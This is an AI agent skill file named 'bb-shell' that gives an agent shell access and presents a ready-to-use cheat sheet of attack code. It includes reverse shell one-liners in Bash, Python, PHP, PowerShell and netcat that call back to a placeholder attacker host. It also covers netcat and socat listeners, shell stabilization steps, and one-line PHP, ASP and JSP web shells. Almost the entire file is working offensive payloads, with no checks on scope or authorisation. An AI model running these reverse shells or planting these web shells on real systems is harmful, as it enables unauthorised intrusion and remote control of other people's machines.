---
name: bb-shell
description: |
  Manage reverse shell listeners, generate payloads, and stabilize shells.
  Provides ready-to-use reverse shell commands for various languages and environments.
argument-hint: "[--listen <port>] [--payload <type>] [--stabilize]"
allowed-tools:
  - Bash
  - Write
  - Read
---

# Shell Management

## Reverse Shell Payloads

### Bash
```bash
bash -i >& /dev/tcp/<ATTACKER>/4444 0>&1
```

### Python
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ATTACKER>",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

### PHP
```php
php -r '$sock=fsockopen("<ATTACKER>",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

### PowerShell
```powershell
$client = New-Object System.Net.Sockets.TCPClient('<ATTACKER>',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

### Netcat
```bash
nc -e /bin/sh <ATTACKER> 4444
# or
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER> 4444 >/tmp/f
```

## Listener Setup
```bash
# Basic netcat
nc -lvnp 4444

# With rlwrap
rlwrap nc -lvnp 4444

# Socat
socat file:`tty`,raw,echo=0 tcp-listen:4444
```

## Shell Stabilization

### Linux
```bash
# Step 1: Spawn PTY
python3 -c 'import pty;pty.spawn("/bin/bash")'

# Step 2: Background (Ctrl+Z)

# Step 3: Fix terminal
stty raw -echo; fg

# Step 4: Set terminal
export TERM=xterm
export SHELL=bash
stty rows <ROWS> columns <COLS>
```

### Windows
```bash
# With rlwrap
rlwrap nc -lvnp 4444

# ConPtyShell for interactive
```

## Web Shells

### PHP
```php
<?php system($_REQUEST['cmd']); ?>
```

### ASP
```asp
<%eval request("cmd")%>
```

### JSP
```jsp
<%= Runtime.getRuntime().exec(request.getParameter("cmd")) %>
```
